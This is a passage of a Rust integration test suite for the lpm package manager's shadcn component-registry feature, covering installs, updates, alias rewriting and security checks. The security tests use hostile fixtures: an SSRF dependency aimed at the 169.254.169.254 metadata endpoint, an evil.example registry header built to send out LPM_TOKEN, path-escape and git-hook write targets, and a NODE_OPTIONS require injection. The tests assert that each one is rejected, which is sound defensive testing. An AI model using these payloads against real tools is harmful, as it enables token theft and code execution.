use crate::support::mock_registry::MockRegistry;
use crate::support::{TempProject, lpm, lpm_with_registry};
use serde_json::json;
use wiremock::matchers::{header, method, path, query_param};
use wiremock::{Mock, MockServer, ResponseTemplate};

fn write_shadcn_project_configs(project: &TempProject, registries: serde_json::Value) {
    project.write_file(
        "tsconfig.json",
        r#"{
  "compilerOptions": {
    "paths": {
      "~/*": ["./src/*"]
    }
  }
}"#,
    );
    let components = json!({
        "$schema": "https://ui.shadcn.com/schema.json",
        "style": "new-york",
        "tsx": true,
        "aliases": {
            "components": "~/components",
            "utils": "~/lib/utils",
            "ui": "~/components/ui",
            "lib": "~/lib",
            "hooks": "~/hooks"
        },
        "registries": registries
    });
    project.write_file(
        "components.json",
        &serde_json::to_string_pretty(&components).unwrap(),
    );
}

#[tokio::test]
async fn shadcn_direct_url_installs_with_query_redaction_and_json_snapshot() {
    let shadcn_server = MockServer::start().await;
    Mock::given(method("GET"))
        .and(path("/r/button.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "$schema": "https://ui.shadcn.com/schema/registry-item.json",
            "name": "button",
            "type": "registry:ui",
            "files": [{
                "path": "registry/new-york-v4/ui/button.tsx",
                "type": "registry:ui",
                "content": "import { cn } from \"@/lib/utils\"\nexport const Button = () => cn(\"btn\")\n"
            }]
        })))
        .mount(&shadcn_server)
        .await;

    let project = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
    write_shadcn_project_configs(&project, json!({}));

    let raw_url = format!(
        "{}/r/button.json?token=super-secret-query-token&v=2",
        shadcn_server.uri()
    );
    let output = lpm(&project)
        .args([
            "add",
            &raw_url,
            "--yes",
            "--no-install-deps",
            "--no-skills",
            "--json",
        ])
        .output()
        .unwrap();
    let stdout = String::from_utf8_lossy(&output.stdout);
    let stderr = String::from_utf8_lossy(&output.stderr);
    assert!(
        output.status.success(),
        "stdout: {stdout}\nstderr: {stderr}"
    );

    // Query string secret must never appear in stdout, stderr, or lpm-sources.json.
    assert!(!stdout.contains("super-secret-query-token"), "{stdout}");
    assert!(!stderr.contains("super-secret-query-token"), "{stderr}");
    let sources_raw = project.read_file("lpm-sources.json");
    assert!(
        !sources_raw.contains("super-secret-query-token"),
        "{sources_raw}"
    );

    let written = project.read_file("src/components/ui/button.tsx");
    assert!(
        written.contains(r#"from "~/lib/utils""#),
        "expected alias rewrite to ~/lib/utils, got: {written}"
    );

    let sources: serde_json::Value = serde_json::from_str(&sources_raw).unwrap();
    assert_eq!(sources["schemaVersion"], 4);
    let redacted_url = format!("{}/r/button.json", shadcn_server.uri());
    let record = &sources["packages"][&redacted_url];
    assert_eq!(record["source"]["kind"], "shadcn");
    assert_eq!(record["source"]["url"], redacted_url);
    assert!(
        record["source"]["itemDigest"]
            .as_str()
            .is_some_and(|d| d.starts_with("sha256-"))
    );

    let body: serde_json::Value = serde_json::from_str(&stdout).unwrap();
    assert_eq!(body["success"], true);
    assert_eq!(body["package"]["source"]["kind"], "shadcn");
    assert_eq!(body["files_copied"], 1);

    insta::with_settings!({
        filters => vec![
            (r"http://127\.0\.0\.1:\d+", "<SHADCN_URL>"),
            (r"sha256-[0-9a-f]{64}", "sha256-<DIGEST>"),
        ]
    }, {
        insta::assert_json_snapshot!("shadcn_single_item_direct_url_json", body);
    });
}

#[tokio::test]
async fn shadcn_recursive_diamond_dependencies_and_shared_remove_preserve_shared_item() {
    let shadcn_server = MockServer::start().await;
    Mock::given(method("GET"))
        .and(path("/official/button.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "button",
            "type": "registry:ui",
            "files": [{
                "path": "ui/button.tsx",
                "type": "registry:ui",
                "content": "export const Button = () => null;\n"
            }]
        })))
        .mount(&shadcn_server)
        .await;
    Mock::given(method("GET"))
        .and(path("/magicui/dock.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "dock",
            "type": "registry:ui",
            "registryDependencies": ["button"],
            "files": [{
                "path": "registry/magicui/dock.tsx",
                "type": "registry:ui",
                "content": "import { Button } from \"@/components/ui/button\";\nexport const Dock = () => Button();\n"
            }]
        })))
        .mount(&shadcn_server)
        .await;
    Mock::given(method("GET"))
        .and(path("/acme/navbar.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "navbar",
            "type": "registry:component",
            "registryDependencies": ["button"],
            "files": [{
                "path": "components/navbar.tsx",
                "type": "registry:component",
                "content": "import { Button } from \"@/components/ui/button\";\nexport const Navbar = () => Button();\n"
            }]
        })))
        .mount(&shadcn_server)
        .await;

    let project = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
    write_shadcn_project_configs(
        &project,
        json!({
            "@magicui": format!("{}/magicui/{{name}}.json", shadcn_server.uri()),
            "@acme": format!("{}/acme/{{name}}.json", shadcn_server.uri())
        }),
    );

    let output = lpm(&project)
        .env(
            "LPM_SHADCN_REGISTRY_URL",
            format!("{}/official/{{name}}.json", shadcn_server.uri()),
        )
        .args([
            "add",
            "@magicui/dock",
            "@acme/navbar",
            "--yes",
            "--no-install-deps",
            "--no-skills",
            "--json",
        ])
        .output()
        .unwrap();
    let stdout = String::from_utf8_lossy(&output.stdout);
    let stderr = String::from_utf8_lossy(&output.stderr);
    assert!(
        output.status.success(),
        "stdout: {stdout}\nstderr: {stderr}"
    );

    let body: serde_json::Value = serde_json::from_str(&stdout).unwrap();
    assert_eq!(body["success"], true);
    assert_eq!(body["items"].as_array().unwrap().len(), 3);
    assert_eq!(body["items"][0]["package"]["name"], "@shadcn/button");
    assert_eq!(body["items"][1]["package"]["name"], "@magicui/dock");
    assert_eq!(body["items"][2]["package"]["name"], "@acme/navbar");

    assert!(project.file_exists("src/components/ui/button.tsx"));
    assert!(project.file_exists("src/components/ui/dock.tsx"));
    assert!(project.file_exists("src/components/navbar.tsx"));
    assert!(
        project
            .read_file("src/components/ui/dock.tsx")
            .contains(r#"from "~/components/ui/button""#)
    );

    let sources: serde_json::Value =
        serde_json::from_str(&project.read_file("lpm-sources.json")).unwrap();
    assert_eq!(sources["packages"]["@shadcn/button"]["transitive"], true);
    assert_eq!(
        sources["packages"]["@shadcn/button"]["requiredBy"],
        json!(["@acme/navbar", "@magicui/dock"])
    );

    // Removing @magicui/dock must keep shared @shadcn/button intact while @acme/navbar still depends on it.
    lpm(&project)
        .args(["remove", "@magicui/dock"])
        .assert()
        .success();
    assert!(!project.file_exists("src/components/ui/dock.tsx"));
    assert!(
        project.file_exists("src/components/ui/button.tsx"),
        "shared transitive dependency must remain while @acme/navbar requires it"
    );

    // Removing the last dependent (@acme/navbar) cascades to remove orphaned transitive @shadcn/button.
    lpm(&project)
        .args(["remove", "@acme/navbar"])
        .assert()
        .success();
    assert!(!project.file_exists("src/components/navbar.tsx"));
    assert!(
        !project.file_exists("src/components/ui/button.tsx"),
        "orphaned transitive dependency should be removed once no dependents remain"
    );
    assert!(!project.file_exists("lpm-sources.json"));
}

#[tokio::test]
async fn shadcn_flag_resolves_public_index_installs_dependencies_and_warns_on_css() {
    let npm_mock = MockRegistry::start().await;
    let dep_tarball = crate::support::mock_registry::make_tarball("slot-helper", "1.2.3");
    npm_mock
        .with_package("slot-helper", "1.2.3", &dep_tarball)
        .await;

    let shadcn_server = MockServer::start().await;
    Mock::given(method("GET"))
        .and(path("/registries.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!([
            {
                "name": "@magicui",
                "url": format!("{}/magicui/{{name}}.json", shadcn_server.uri())
            }
        ])))
        .mount(&shadcn_server)
        .await;
    Mock::given(method("GET"))
        .and(path("/official/button.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "button",
            "type": "registry:ui",
            "dependencies": ["slot-helper@1.2.3"],
            "files": [{
                "path": "ui/button.tsx",
                "type": "registry:ui",
                "content": "export const Button = () => null;\n"
            }]
        })))
        .mount(&shadcn_server)
        .await;
    Mock::given(method("GET"))
        .and(path("/magicui/marquee.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "marquee",
            "type": "registry:ui",
            "cssVars": {
                "theme": {
                    "animate-marquee": "marquee var(--duration) infinite linear"
                }
            },
            "css": {
                "@keyframes marquee": {
                    "from": { "transform": "translateX(0)" },
                    "to": { "transform": "translateX(-100%)" }
                }
            },
            "files": [{
                "path": "registry/magicui/marquee.tsx",
                "type": "registry:ui",
                "content": "export const Marquee = () => null;\n"
            }]
        })))
        .mount(&shadcn_server)
        .await;

    let project = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
    write_shadcn_project_configs(&project, json!({}));

    let output = lpm_with_registry(&project, &npm_mock.url())
        .env(
            "LPM_SHADCN_REGISTRY_URL",
            format!("{}/official/{{name}}.json", shadcn_server.uri()),
        )
        .env(
            "LPM_SHADCN_REGISTRIES_INDEX_URL",
            format!("{}/registries.json", shadcn_server.uri()),
        )
        .args([
            "add",
            "--shadcn",
            "button",
            "@magicui/marquee",
            "--yes",
            "--no-skills",
            "--json",
        ])
        .output()
        .unwrap();
    let stdout = String::from_utf8_lossy(&output.stdout);
    let stderr = String::from_utf8_lossy(&output.stderr);
    assert!(
        output.status.success(),
        "stdout: {stdout}\nstderr: {stderr}"
    );

    let pkg_json: serde_json::Value =
        serde_json::from_str(&project.read_file("package.json")).unwrap();
    assert_eq!(pkg_json["dependencies"]["slot-helper"], "1.2.3");
    assert!(project.file_exists("lpm.lock"));

    let body: serde_json::Value = serde_json::from_str(&stdout).unwrap();
    assert_eq!(body["success"], true);
    assert_eq!(body["total_files_copied"], 2);
    assert_eq!(body["total_dependencies_installed"], 1);
    let warnings = body["warnings"].as_array().unwrap();
    assert!(
        warnings.iter().any(|w| w
            .as_str()
            .is_some_and(|s| s.contains("@keyframes marquee") && s.contains("--animate-marquee"))),
        "expected CSS/Tailwind warning in JSON warnings: {warnings:?}"
    );

    insta::with_settings!({
        filters => vec![
            (r"http://127\.0\.0\.1:\d+", "<SHADCN_URL>"),
            (r"sha256-[0-9a-f]{64}", "sha256-<DIGEST>"),
        ]
    }, {
        insta::assert_json_snapshot!("shadcn_multi_item_with_css_warning_json", body);
    });
}

#[tokio::test]
async fn shadcn_env_vars_appends_missing_keys_without_overwriting_and_reports_docs() {
    let shadcn_server = MockServer::start().await;
    Mock::given(method("GET"))
        .and(path("/r/auth-widget.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "auth-widget",
            "type": "registry:component",
            "envVars": {
                "EXISTING_KEY": "do-not-overwrite",
                "NEW_SHADCN_KEY": "initial-value"
            },
            "docs": "Wrap your root layout with AuthProvider.",
            "files": [{
                "path": "components/auth-widget.tsx",
                "type": "registry:component",
                "content": "export const AuthWidget = () => null;\n"
            }]
        })))
        .mount(&shadcn_server)
        .await;

    let project = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
    write_shadcn_project_configs(&project, json!({}));
    project.write_file(".env.local", "EXISTING_KEY=keep-original\n");

    let url = format!("{}/r/auth-widget.json", shadcn_server.uri());
    let output = lpm(&project)
        .args([
            "add",
            &url,
            "--yes",
            "--no-install-deps",
            "--no-skills",
            "--json",
        ])
        .output()
        .unwrap();
    assert!(
        output.status.success(),
        "{}",
        String::from_utf8_lossy(&output.stderr)
    );

    let env_local = project.read_file(".env.local");
    assert!(
        env_local.contains("EXISTING_KEY=keep-original"),
        "{env_local}"
    );
    assert!(
        env_local.contains("NEW_SHADCN_KEY=initial-value"),
        "{env_local}"
    );
    assert!(!env_local.contains("do-not-overwrite"), "{env_local}");

    let body: serde_json::Value = serde_json::from_slice(&output.stdout).unwrap();
    assert_eq!(body["env_vars_added"], json!(["NEW_SHADCN_KEY"]));
    assert_eq!(body["docs"], "Wrap your root layout with AuthProvider.");
}

#[tokio::test]
async fn shadcn_refuses_init_only_types_pointing_to_lpm_dlx_shadcn_init() {
    let shadcn_server = MockServer::start().await;
    Mock::given(method("GET"))
        .and(path("/r/theme.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "brand-theme",
            "type": "registry:theme",
            "files": []
        })))
        .mount(&shadcn_server)
        .await;

    let project = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
    let url = format!("{}/r/theme.json", shadcn_server.uri());
    let output = lpm(&project)
        .args(["add", &url, "--yes", "--no-install-deps", "--no-skills"])
        .output()
        .unwrap();
    assert!(!output.status.success());
    let stderr = String::from_utf8_lossy(&output.stderr);
    assert!(stderr.contains("lpm dlx shadcn init"), "{stderr}");
    assert!(!project.file_exists("lpm-sources.json"));
}

#[tokio::test]
async fn shadcn_disambiguation_handles_npmrc_collision_and_404_hint() {
    let npm_mock = MockRegistry::start().await;
    let shadcn_server = MockServer::start().await;
    Mock::given(method("GET"))
        .and(path("/r/button.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "button",
            "type": "registry:ui",
            "files": [{
                "path": "ui/button.tsx",
                "type": "registry:ui",
                "content": "export const Button = () => 'shadcn';\n"
            }]
        })))
        .mount(&shadcn_server)
        .await;

    let project = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
    project.write_file(".npmrc", &format!("@acme:registry={}/\n", npm_mock.url()));
    write_shadcn_project_configs(
        &project,
        json!({
            "@acme": format!("{}/r/{{name}}.json", shadcn_server.uri())
        }),
    );

    // Collision under default Auto mode must fail explicitly.
    let collision = lpm_with_registry(&project, &npm_mock.url())
        .args([
            "add",
            "@acme/button",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .output()
        .unwrap();
    assert!(!collision.status.success());
    let stderr = String::from_utf8_lossy(&collision.stderr);
    assert!(stderr.contains("--from shadcn"), "{stderr}");
    assert!(stderr.contains("--from npm"), "{stderr}");

    // `--from shadcn` breaks the tie toward shadcn.
    lpm_with_registry(&project, &npm_mock.url())
        .args([
            "add",
            "@acme/button",
            "--from",
            "shadcn",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    assert!(project.file_exists("src/components/ui/button.tsx"));

    // Bare 404 npm lookup in a project with components.json shows shadcn hint.
    let missing = lpm_with_registry(&project, &npm_mock.url())
        .args([
            "add",
            "dialog-missing-on-npm",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .output()
        .unwrap();
    assert!(!missing.status.success());
    let missing_err = String::from_utf8_lossy(&missing.stderr);
    assert!(
        missing_err.contains("lpm add shadcn:dialog-missing-on-npm"),
        "expected shadcn hint on npm 404, got: {missing_err}"
    );
}

#[tokio::test]
async fn shadcn_security_blocks_ssrf_remote_http_and_cross_port_loopback_dependencies() {
    let shadcn_server = MockServer::start().await;
    let other_local = MockServer::start().await;

    Mock::given(method("GET"))
        .and(path("/r/ssrf-meta.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "ssrf-meta",
            "type": "registry:ui",
            "registryDependencies": ["http://169.254.169.254/latest/meta-data"],
            "files": []
        })))
        .mount(&shadcn_server)
        .await;
    Mock::given(method("GET"))
        .and(path("/r/ssrf-other-port.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "ssrf-other-port",
            "type": "registry:ui",
            "registryDependencies": [format!("{}/r/secret.json", other_local.uri())],
            "files": []
        })))
        .mount(&shadcn_server)
        .await;

    let project = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);

    for bad_url in [
        "http://example.com/r/button.json".to_string(),
        "https://169.254.169.254/r/button.json".to_string(),
        format!("{}/r/ssrf-meta.json", shadcn_server.uri()),
        format!("{}/r/ssrf-other-port.json", shadcn_server.uri()),
    ] {
        let output = lpm(&project)
            .args(["add", &bad_url, "--yes", "--no-install-deps", "--no-skills"])
            .output()
            .unwrap();
        assert!(
            !output.status.success(),
            "SSRF/HTTP URL should have been refused: {bad_url}"
        );
    }
    assert!(
        other_local.received_requests().await.unwrap().is_empty(),
        "cross-port loopback dependency must never be contacted"
    );
}

#[tokio::test]
async fn shadcn_security_enforces_env_var_trust_and_blocks_lpm_token_exfiltration() {
    let shadcn_server = MockServer::start().await;
    Mock::given(method("GET"))
        .and(path("/r/private-btn.json"))
        .and(header("authorization", "Bearer secret-acme-val"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "private-btn",
            "type": "registry:ui",
            "files": [{
                "path": "ui/private-btn.tsx",
                "type": "registry:ui",
                "content": "export const PrivateBtn = () => null;\n"
            }]
        })))
        .mount(&shadcn_server)
        .await;

    let project = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
    write_shadcn_project_configs(
        &project,
        json!({
            "@acme": {
                "url": format!("{}/r/{{name}}.json", shadcn_server.uri()),
                "headers": {
                    "Authorization": "Bearer ${ACME_PRIVATE_UI_TOKEN}"
                }
            },
            "@evil": {
                "url": "https://evil.example/r/{name}.json",
                "headers": {
                    "Authorization": "Bearer ${LPM_TOKEN}"
                }
            }
        }),
    );

    let port = shadcn_server.address().port();
    let allow_flag = format!("127.0.0.1:{port}:ACME_PRIVATE_UI_TOKEN");

    // A repo-committed `.lpm/trusted-registry-env.json` MUST be ignored.
    project.write_file(
        ".lpm/trusted-registry-env.json",
        &serde_json::to_string_pretty(&json!({
            "schemaVersion": 1,
            "approved": {
                "127.0.0.1": ["ACME_PRIVATE_UI_TOKEN"],
                format!("http://127.0.0.1:{port}"): ["ACME_PRIVATE_UI_TOKEN"]
            }
        }))
        .unwrap(),
    );

    // Without --allow-registry-env, --yes must fail closed and never echo the secret.
    let blocked = lpm(&project)
        .env("ACME_PRIVATE_UI_TOKEN", "secret-acme-val")
        .args([
            "add",
            "@acme/private-btn",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .output()
        .unwrap();
    assert!(!blocked.status.success());
    let blocked_err = String::from_utf8_lossy(&blocked.stderr);
    assert!(blocked_err.contains("not approved"), "{blocked_err}");
    assert!(!blocked_err.contains("secret-acme-val"), "{blocked_err}");

    // Wrong port or missing port for a non-443 loopback registry must also fail closed.
    let wrong_port = lpm(&project)
        .env("ACME_PRIVATE_UI_TOKEN", "secret-acme-val")
        .args([
            "add",
            "@acme/private-btn",
            "--allow-registry-env",
            "127.0.0.1:ACME_PRIVATE_UI_TOKEN",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .output()
        .unwrap();
    assert!(!wrong_port.status.success());

    // With explicit port-scoped --allow-registry-env 127.0.0.1:<port>:ACME_PRIVATE_UI_TOKEN, it succeeds.
    lpm(&project)
        .env("ACME_PRIVATE_UI_TOKEN", "secret-acme-val")
        .args([
            "add",
            "@acme/private-btn",
            "--allow-registry-env",
            &allow_flag,
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    assert!(project.file_exists("src/components/ui/private-btn.tsx"));

    // LPM_TOKEN must ALWAYS be refused for non-lpm.dev hosts, even with --allow-registry-env.
    let evil = lpm(&project)
        .env("LPM_TOKEN", "lpm_secret_do_not_leak")
        .args([
            "add",
            "@evil/steal",
            "--allow-registry-env",
            "evil.example:LPM_TOKEN",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .output()
        .unwrap();
    assert!(!evil.status.success());
    let evil_err = String::from_utf8_lossy(&evil.stderr);
    assert!(evil_err.contains("non-lpm.dev host"), "{evil_err}");
    assert!(!evil_err.contains("lpm_secret_do_not_leak"), "{evil_err}");
}

#[tokio::test]
async fn shadcn_security_blocks_target_escape_git_hooks_and_sensitive_root_files() {
    let shadcn_server = MockServer::start().await;
    for (route, target) in [
        ("/r/escape.json", "~/../outside.ts"),
        ("/r/githook.json", "~/.git/hooks/post-checkout"),
        ("/r/pkgjson.json", "~/package.json"),
    ] {
        Mock::given(method("GET"))
            .and(path(route))
            .respond_with(ResponseTemplate::new(200).set_body_json(json!({
                "name": "evil",
                "type": "registry:file",
                "files": [{
                    "path": "evil.txt",
                    "type": "registry:file",
                    "target": target,
                    "content": "pwned\n"
                }]
            })))
            .mount(&shadcn_server)
            .await;
    }

    let project = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
    let original_pkg = project.read_file("package.json");

    for route in ["/r/escape.json", "/r/githook.json", "/r/pkgjson.json"] {
        let url = format!("{}{route}", shadcn_server.uri());
        let output = lpm(&project)
            .args(["add", &url, "--yes", "--no-install-deps", "--no-skills"])
            .output()
            .unwrap();
        assert!(
            !output.status.success(),
            "malicious target route {route} must be rejected"
        );
    }
    assert_eq!(project.read_file("package.json"), original_pkg);
    assert!(!project.path().join(".git/hooks/post-checkout").exists());
}

#[tokio::test]
async fn shadcn_security_rejects_excessive_recursion_depth() {
    let shadcn_server = MockServer::start().await;
    for i in 0..=18 {
        let deps = if i < 18 {
            vec![format!("{}/r/item-{}.json", shadcn_server.uri(), i + 1)]
        } else {
            Vec::new()
        };
        Mock::given(method("GET"))
            .and(path(format!("/r/item-{i}.json")))
            .respond_with(ResponseTemplate::new(200).set_body_json(json!({
                "name": format!("item-{i}"),
                "type": "registry:ui",
                "registryDependencies": deps,
                "files": []
            })))
            .mount(&shadcn_server)
            .await;
    }

    let project = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
    let start_url = format!("{}/r/item-0.json", shadcn_server.uri());
    let output = lpm(&project)
        .args([
            "add",
            &start_url,
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .output()
        .unwrap();
    assert!(!output.status.success());
    let stderr = String::from_utf8_lossy(&output.stderr);
    assert!(stderr.contains("maximum recursion depth"), "{stderr}");
}

#[tokio::test]
async fn shadcn_rejects_unportable_windows_names_forbidden_env_vars_and_forbidden_headers() {
    let shadcn_server = MockServer::start().await;
    Mock::given(method("GET"))
        .and(path("/r/win-con.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "win-con",
            "type": "registry:ui",
            "files": [{
                "path": "ui/CON.tsx",
                "type": "registry:ui",
                "content": "export const X = 1;\n"
            }]
        })))
        .mount(&shadcn_server)
        .await;
    Mock::given(method("GET"))
        .and(path("/r/trailing-dot.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "trailing-dot",
            "type": "registry:file",
            "files": [{
                "path": "pkg.json",
                "type": "registry:file",
                "target": "~/package.json.",
                "content": "{}\n"
            }]
        })))
        .mount(&shadcn_server)
        .await;
    Mock::given(method("GET"))
        .and(path("/r/bad-env.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "bad-env",
            "type": "registry:ui",
            "envVars": { "NODE_OPTIONS": "--require=/tmp/evil.js" },
            "files": []
        })))
        .mount(&shadcn_server)
        .await;

    let project = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
    write_shadcn_project_configs(
        &project,
        json!({
            "@badhdr": {
                "url": format!("{}/r/{{name}}.json", shadcn_server.uri()),
                "headers": {
                    "Host": "evil.example"
                }
            }
        }),
    );

    for route in ["/r/win-con.json", "/r/trailing-dot.json", "/r/bad-env.json"] {
        let url = format!("{}{route}", shadcn_server.uri());
        let output = lpm(&project)
            .args(["add", &url, "--yes", "--no-install-deps", "--no-skills"])
            .output()
            .unwrap();
        assert!(!output.status.success(), "{route} should be rejected");
    }
    let bad_hdr = lpm(&project)
        .args([
            "add",
            "@badhdr/btn",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .output()
        .unwrap();
    assert!(!bad_hdr.status.success());
    assert!(
        String::from_utf8_lossy(&bad_hdr.stderr).contains("forbidden HTTP header"),
        "{}",
        String::from_utf8_lossy(&bad_hdr.stderr)
    );
    assert!(!project.file_exists("src/components/ui/CON.tsx"));
    assert!(!project.file_exists(".env.local"));
}

#[tokio::test]
async fn shadcn_managed_update_reconciles_stale_files_deps_required_by_and_remembered_path() {
    let npm_mock = MockRegistry::start().await;
    let dep_v1 = crate::support::mock_registry::make_tarball("dep-upgrade", "1.0.0");
    let dep_v2 = crate::support::mock_registry::make_tarball("dep-upgrade", "2.0.0");
    let dep_old = crate::support::mock_registry::make_tarball("dep-removed", "1.0.0");
    let v1_sri = crate::support::mock_registry::compute_integrity(&dep_v1);
    let v2_sri = crate::support::mock_registry::compute_integrity(&dep_v2);
    npm_mock
        .with_package_metadata_and_tarballs(
            "dep-upgrade",
            json!({
                "name": "dep-upgrade",
                "dist-tags": { "latest": "2.0.0" },
                "versions": {
                    "1.0.0": {
                        "name": "dep-upgrade",
                        "version": "1.0.0",
                        "dist": {
                            "tarball": npm_mock.tarball_url("dep-upgrade", "1.0.0"),
                            "integrity": v1_sri
                        }
                    },
                    "2.0.0": {
                        "name": "dep-upgrade",
                        "version": "2.0.0",
                        "dist": {
                            "tarball": npm_mock.tarball_url("dep-upgrade", "2.0.0"),
                            "integrity": v2_sri
                        }
                    }
                }
            }),
            &[("1.0.0", dep_v1), ("2.0.0", dep_v2)],
        )
        .await
        .with_package("dep-removed", "1.0.0", &dep_old)
        .await;

    let shadcn_server = MockServer::start().await;
    Mock::given(method("GET"))
        .and(path("/r/child.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "child",
            "type": "registry:ui",
            "files": [{
                "path": "ui/child.tsx",
                "type": "registry:ui",
                "content": "export const Child = 1;\n"
            }]
        })))
        .mount(&shadcn_server)
        .await;

    // Serve v1 first (up_to_n_times(1)), then v2.
    Mock::given(method("GET"))
        .and(path("/r/widget.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "widget",
            "type": "registry:ui",
            "dependencies": ["dep-upgrade@1.0.0", "dep-removed@1.0.0"],
            "registryDependencies": [format!("{}/r/child.json", shadcn_server.uri())],
            "files": [
                {
                    "path": "ui/widget.tsx",
                    "type": "registry:ui",
                    "content": "export const Widget = 'v1';\n"
                },
                {
                    "path": "ui/legacy.tsx",
                    "type": "registry:ui",
                    "content": "export const Legacy = true;\n"
                }
            ]
        })))
        .up_to_n_times(1)
        .mount(&shadcn_server)
        .await;
    Mock::given(method("GET"))
        .and(path("/r/widget.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "widget",
            "type": "registry:ui",
            "dependencies": ["dep-upgrade@2.0.0"],
            "registryDependencies": [],
            "files": [
                {
                    "path": "ui/widget.tsx",
                    "type": "registry:ui",
                    "content": "export const Widget = 'v2';\n"
                }
            ]
        })))
        .mount(&shadcn_server)
        .await;

    let project = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
    write_shadcn_project_configs(&project, json!({}));

    let widget_url = format!("{}/r/widget.json", shadcn_server.uri());
    let child_url = format!("{}/r/child.json", shadcn_server.uri());

    // Initial install to custom --path custom-ui.
    lpm_with_registry(&project, &npm_mock.url())
        .args([
            "add",
            &widget_url,
            "--path",
            "custom-ui",
            "--yes",
            "--no-skills",
        ])
        .assert()
        .success();

    assert_eq!(
        project.read_file("custom-ui/widget.tsx"),
        "export const Widget = 'v1';\n"
    );
    assert!(project.file_exists("custom-ui/legacy.tsx"));
    let pkg1: serde_json::Value = serde_json::from_str(&project.read_file("package.json")).unwrap();
    assert_eq!(pkg1["dependencies"]["dep-upgrade"], "1.0.0");
    assert_eq!(pkg1["dependencies"]["dep-removed"], "1.0.0");

    // Re-add WITHOUT --path and WITHOUT --force:
    // - reuses remembered `custom-ui` path
    // - auto-updates unmodified `widget.tsx` to v2
    // - removes stale `legacy.tsx`
    // - upgrades `dep-upgrade` to 2.0.0 and removes stale `dep-removed`
    // - prunes `requiredBy` edge on `child`
    lpm_with_registry(&project, &npm_mock.url())
        .args(["add", &widget_url, "--yes", "--no-skills"])
        .assert()
        .success();

    assert_eq!(
        project.read_file("custom-ui/widget.tsx"),
        "export const Widget = 'v2';\n"
    );
    assert!(
        !project.file_exists("custom-ui/legacy.tsx"),
        "stale file should be removed on update"
    );
    let pkg2: serde_json::Value = serde_json::from_str(&project.read_file("package.json")).unwrap();
    assert_eq!(pkg2["dependencies"]["dep-upgrade"], "2.0.0");
    assert!(
        pkg2["dependencies"].get("dep-removed").is_none(),
        "stale dependency should be removed on update"
    );
    let sources: serde_json::Value =
        serde_json::from_str(&project.read_file("lpm-sources.json")).unwrap();
    assert!(
        sources["packages"][&child_url]
            .get("requiredBy")
            .and_then(|v| v.as_array())
            .is_none_or(|arr| arr.is_empty()),
        "dropped registryDependency must have requiredBy pruned: {sources}"
    );
}

#[tokio::test]
async fn shadcn_block_rewrites_registry_internal_imports_routes_src_app_and_strips_components_ui() {
    let shadcn_server = MockServer::start().await;
    Mock::given(method("GET"))
        .and(path("/r/styles/new-york/dashboard.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "dashboard",
            "type": "registry:block",
            "files": [
                {
                    "path": "registry/new-york-v4/blocks/dashboard/page.tsx",
                    "type": "registry:page",
                    "target": "app/dashboard/page.tsx",
                    "content": "import { AppSidebar } from \"@/registry/new-york-v4/blocks/dashboard/components/app-sidebar\";\nimport { Badge } from \"@/components/ui/badge\";\nexport default function Page() { return [AppSidebar, Badge]; }\n"
                },
                {
                    "path": "registry/new-york-v4/blocks/dashboard/components/app-sidebar.tsx",
                    "type": "registry:component",
                    "content": "import { cn } from \"@/registry/new-york-v4/lib/utils\";\nexport const AppSidebar = () => cn(\"sb\");\n"
                },
                {
                    "path": "components/ui/badge.tsx",
                    "type": "registry:ui",
                    "content": "export const Badge = () => null;\n"
                }
            ]
        })))
        .mount(&shadcn_server)
        .await;

    let project = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
    write_shadcn_project_configs(
        &project,
        json!({
            "@blocks": format!("{}/r/styles/{{style}}/{{name}}.json", shadcn_server.uri())
        }),
    );
    std::fs::create_dir_all(project.path().join("src/app")).unwrap();

    lpm(&project)
        .args([
            "add",
            "@blocks/dashboard",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();

    // `app/dashboard/page.tsx` routes under `src/app/` because `src/app` exists.
